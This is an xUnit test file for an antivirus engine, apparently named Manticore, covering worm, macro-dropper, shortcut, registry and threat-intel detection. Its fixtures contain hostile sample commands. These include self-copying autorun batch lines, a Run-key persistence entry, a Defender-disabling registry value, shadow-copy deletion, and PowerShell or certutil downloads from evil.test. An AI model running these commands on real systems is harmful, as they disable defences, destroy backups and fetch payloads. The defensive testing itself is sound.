using System.IO.Compression;
using System.Text;
using Manticore.Core;
using Manticore.Core.Detection;
using Manticore.Core.Models;
using Manticore.Core.Signatures;
using Xunit;

namespace Manticore.Tests;

public class DetectionMechanismsTests : IDisposable
{
    private readonly string _dir = Path.Combine(Path.GetTempPath(), "manticore-detmech", Guid.NewGuid().ToString("N"));
    public DetectionMechanismsTests() => Directory.CreateDirectory(_dir);
    public void Dispose() { try { Directory.Delete(_dir, true); } catch (IOException) { } }

    // ---- worm / file infector ------------------------------------------------

    private static byte[] FakePeWithEmbeddedPe()
    {
        var pe = new byte[0x800];
        pe[0] = (byte)'M'; pe[1] = (byte)'Z';
        BitConverter.GetBytes(0x80).CopyTo(pe, 0x3C);
        pe[0x80] = (byte)'P'; pe[0x81] = (byte)'E';
        BitConverter.GetBytes((ushort)1).CopyTo(pe, 0x86);          // one section
        BitConverter.GetBytes((ushort)0xE0).CopyTo(pe, 0x80 + 4 + 16); // optional header size
        var s = 0x80 + 0x18 + 0xE0;
        BitConverter.GetBytes(0x200u).CopyTo(pe, s + 16);           // raw size
        BitConverter.GetBytes(0x400u).CopyTo(pe, s + 20);           // raw pointer
        // overlay starting at 0x600 with a complete inner PE
        pe[0x600] = (byte)'M'; pe[0x601] = (byte)'Z';
        BitConverter.GetBytes(0x40).CopyTo(pe, 0x600 + 0x3C);
        pe[0x640] = (byte)'P'; pe[0x641] = (byte)'E';
        return pe;
    }

    [Fact]
    public void Worm_DetectsEmbeddedPeInOverlay()
    {
        var verdict = WormHeuristics.Analyze("infected.exe", FakePeWithEmbeddedPe());
        Assert.True(verdict.IsMalicious);
        Assert.Contains(verdict.Findings, f => f.Contains("Embedded PE"));
    }

    [Fact]
    public void Worm_CleanPe_HasNoEmbeddedImage()
    {
        var pe = new byte[0x400];
        pe[0] = (byte)'M'; pe[1] = (byte)'Z';
        BitConverter.GetBytes(0x80).CopyTo(pe, 0x3C);
        pe[0x80] = (byte)'P'; pe[0x81] = (byte)'E';
        Assert.False(WormHeuristics.HasEmbeddedPe(pe, out _));
    }

    [Fact]
    public void Worm_DetectsPropagationScript()
    {
        var bat = "@echo off\r\ncopy %0 D:\\\r\nattrib +h +s D:\\autorun.inf\r\nreg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v x /d x.exe\r\n";
        var verdict = WormHeuristics.Analyze("worm.bat", Encoding.ASCII.GetBytes(bat));
        Assert.True(verdict.Severity >= ThreatSeverity.Medium);
        Assert.Contains(verdict.Findings, f => f.Contains("autorun.inf"));
        Assert.Contains(verdict.Findings, f => f.Contains("Self-copying"));
    }

    [Fact]
    public void Worm_DetectsDoubleExtension()
    {
        Assert.True(WormHeuristics.IsDoubleExtension("invoice.pdf.exe"));
        Assert.True(WormHeuristics.IsDoubleExtension("photo.jpg.scr"));
        Assert.False(WormHeuristics.IsDoubleExtension("setup.exe"));
        Assert.False(WormHeuristics.IsDoubleExtension("report.pdf"));
    }

    [Fact]
    public void Engine_DetectsInfectedExecutable()
    {
        var path = Path.Combine(_dir, "infected.exe");
        File.WriteAllBytes(path, FakePeWithEmbeddedPe());
        var engine = new ManticoreEngine(new SignatureDatabase { Version = "test" });
        var result = engine.ScanFile(path);
        Assert.True(result.IsThreat);
        Assert.Contains("Worm", result.Threat!.ThreatName);
    }

    // ---- document / macro / shortcut ----------------------------------------

    private static byte[] MacroDocmBytes()
    {
        using var ms = new MemoryStream();
        using (var zip = new ZipArchive(ms, ZipArchiveMode.Create, leaveOpen: true))
        {
            var entry = zip.CreateEntry("word/vbaProject.bin");
            using var s = entry.Open();
            var macro = Encoding.ASCII.GetBytes(
                "Sub AutoOpen()\r\nShell \"powershell -enc AAAA\"\r\nCreateObject(\"WScript.Shell\").Run \"cmd\"\r\nURLDownloadToFile\r\nEnd Sub");
            s.Write(macro, 0, macro.Length);
        }
        return ms.ToArray();
    }

    [Fact]
    public void Document_DetectsMacroDropper()
    {
        var verdict = DocumentAnalyzer.Analyze("invoice.docm", MacroDocmBytes());
        Assert.NotNull(verdict);
        Assert.True(verdict!.IsMalicious);
        Assert.Contains(verdict.Findings, f => f.Contains("VBA macro"));
        Assert.Contains(verdict.Findings, f => f.Contains("auto-execution"));
    }

    [Fact]
    public void Document_PlainDocxWithoutMacro_IsNotFlagged()
    {
        using var ms = new MemoryStream();
        using (var zip = new ZipArchive(ms, ZipArchiveMode.Create, leaveOpen: true))
        {
            var entry = zip.CreateEntry("word/document.xml");
            using var s = entry.Open();
            var xml = Encoding.ASCII.GetBytes("<w:document>hello</w:document>");
            s.Write(xml, 0, xml.Length);
        }
        Assert.Null(DocumentAnalyzer.Analyze("letter.docx", ms.ToArray()));
    }

    [Fact]
    public void Document_FlagsRunKeyAndDefenderTamperingInRegFile()
    {
        var reg = "Windows Registry Editor Version 5.00\r\n[HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run]\r\n\"up\"=\"x.exe\"\r\n[HKEY_LOCAL_MACHINE\\SOFTWARE\\Policies\\Microsoft\\Windows Defender]\r\n\"DisableAntiSpyware\"=dword:00000001\r\n";
        var verdict = DocumentAnalyzer.Analyze("payload.reg", Encoding.UTF8.GetBytes(reg));
        Assert.NotNull(verdict);
        Assert.True(verdict!.IsMalicious);
        Assert.Contains(verdict.Findings, f => f.Contains("persistence") || f.Contains("Run"));
    }

    [Fact]
    public void Document_FlagsShortcutLaunchingPowerShell()
    {
        var lnk = new byte[0x200];
        lnk[0] = 0x4C; lnk[1] = 0x00; lnk[2] = 0x00; lnk[3] = 0x00;
        lnk[4] = 0x01; lnk[5] = 0x14; lnk[6] = 0x02; lnk[7] = 0x00;
        var payload = Encoding.ASCII.GetBytes("powershell.exe -NoP -W hidden -Enc AA http://evil.test/x.ps1");
        payload.CopyTo(lnk, 0x80);
        var verdict = DocumentAnalyzer.Analyze("invoice.lnk", lnk);
        Assert.NotNull(verdict);
        Assert.True(verdict!.IsMalicious);
    }

    [Fact]
    public void Engine_DetectsMacroDropperFile()
    {
        var path = Path.Combine(_dir, "invoice.docm");
        File.WriteAllBytes(path, MacroDocmBytes());
        var engine = new ManticoreEngine(new SignatureDatabase { Version = "test" });
        var result = engine.ScanFile(path);
        Assert.True(result.IsThreat);
        Assert.Contains("Document", result.Threat!.ThreatName);
    }

    // ---- threat-intel matching ----------------------------------------------

    private const string IntelJson = """
    { "Network": [
      { "Value": "evil-c2-test.example", "Kind": "domain", "Threat": "c2", "Family": "test-family", "Source": "unit-test" },
      { "Value": "http://drop-test.example/payload.bin", "Kind": "url", "Threat": "malware", "Family": "test-family", "Source": "unit-test" },
      { "Value": "203.0.113.77", "Kind": "ip", "Threat": "botnet", "Family": "test-family", "Source": "unit-test" },
      { "Value": "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa", "Kind": "sha256", "Threat": "trojan", "Family": "test-family", "Source": "unit-test" }
    ] }
    """;

    [Fact]
    public void Intel_IndexParsesAndMatchesDomainUrlIpAndHash()
    {
        var idx = ThreatIntelIndex.FromJson(IntelJson);
        Assert.Equal(5, idx.Count); // 1 hash + 1 url + 1 ip + 2 domains (url host derived)
        Assert.NotNull(idx.Match(Encoding.ASCII.GetBytes("connect to evil-c2-test.example now"), ""));
        Assert.NotNull(idx.Match(Encoding.ASCII.GetBytes("GET http://drop-test.example/payload.bin HTTP/1.1"), ""));
        Assert.NotNull(idx.Match(Encoding.ASCII.GetBytes("beacon 203.0.113.77:443"), ""));
        Assert.Equal("trojan", idx.Match(new byte[] { 1, 2, 3 }, new string('a', 64))!.Threat);
        Assert.Null(idx.Match(Encoding.ASCII.GetBytes("nothing to see here"), "deadbeef"));
    }

    [Fact]
    public void Intel_EmptyOrCorruptJsonIsSafe()
    {
        Assert.Equal(0, ThreatIntelIndex.FromJson("").Count);
        Assert.Equal(0, ThreatIntelIndex.FromJson("{not json").Count);
        Assert.Equal(0, ThreatIntelIndex.Load(Path.Combine(_dir, "missing")).Count);
    }

    [Fact]
    public void Engine_MatchesThreatIntelIndicatorInScannedFile()
    {
        File.WriteAllText(Path.Combine(_dir, "threat-intel.json"), IntelJson);
        var engine = new ManticoreEngine(new SignatureDatabase { Version = "test" });
        engine.ReplaceIntel(ThreatIntelIndex.Load(_dir));
        Assert.Equal(5, engine.ThreatIntelCount);

        var sample = Path.Combine(_dir, "notes.txt");
        File.WriteAllText(sample, "please contact http://drop-test.example/payload.bin for the update");
        var result = engine.ScanFile(sample);
        Assert.True(result.IsThreat);
        Assert.Equal("ThreatIntel.KnownIndicator", result.Threat!.ThreatName);
        Assert.Contains("drop-test.example", result.Threat.Evidence);
    }

    [Fact]
    public void Intel_LargeFile_MatchesIndicatorsBeyondAndAcrossChunkBoundary()
    {
        var idx = ThreatIntelIndex.FromJson(IntelJson);
        // 6 MiB file: first indicator past the old 4 MiB silent-skip point,
        // second straddling the 4 MiB chunk boundary so chunk overlap is proven.
        var data = new byte[6 * 1024 * 1024];
        var fill = Encoding.ASCII.GetBytes("filler text with no indicators. ");
        for (var i = 0; i < data.Length; i += fill.Length) fill.CopyTo(data, i);
        var ip = Encoding.ASCII.GetBytes("beacon 203.0.113.77 now");
        ip.CopyTo(data, 4 * 1024 * 1024 + 4096);
        Assert.NotNull(idx.Match(data, ""));

        var domain = Encoding.ASCII.GetBytes("contact evil-c2-test.example today");
        domain.CopyTo(data, 4 * 1024 * 1024 - domain.Length / 2);
        Assert.NotNull(idx.Match(data, ""));
        Assert.Null(idx.Match(new byte[6 * 1024 * 1024], ""));
    }

    [Fact]
    public void Engine_CleanFileNotFlaggedWithoutIntelMatch()
    {
        File.WriteAllText(Path.Combine(_dir, "threat-intel.json"), IntelJson);
        var engine = new ManticoreEngine(new SignatureDatabase { Version = "test" });
        engine.ReplaceIntel(ThreatIntelIndex.Load(_dir));
        var sample = Path.Combine(_dir, "clean.txt");
        File.WriteAllText(sample, "quarterly report numbers and appendix");
        var result = engine.ScanFile(sample);
        Assert.False(result.IsThreat);
    }

    // ---- batch .bat through the engine --------------------------------------

    [Fact]
    public void Engine_DetectsMaliciousBatchFile()
    {
        var bat = "@echo off\r\nvssadmin delete shadows /all /quiet\r\nreg add HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run /v up /d c:\\x.exe\r\ncertutil -urlcache -f http://evil.test/p.exe c:\\p.exe\r\n";
        var path = Path.Combine(_dir, "drop.bat");
        File.WriteAllText(path, bat);
        var engine = new ManticoreEngine(new SignatureDatabase { Version = "test" });
        var result = engine.ScanFile(path);
        Assert.True(result.IsThreat);
        Assert.Contains("Heuristic", result.Threat!.ThreatName);
    }

    [Fact]
    public void Engine_CleanBatchFileStaysClean()
    {
        var path = Path.Combine(_dir, "clean.bat");
        File.WriteAllText(path, "@echo off\r\necho building\r\nxcopy /y a.txt b.txt\r\n");
        var engine = new ManticoreEngine(new SignatureDatabase { Version = "test" });
        Assert.False(engine.ScanFile(path).IsThreat);
    }
}
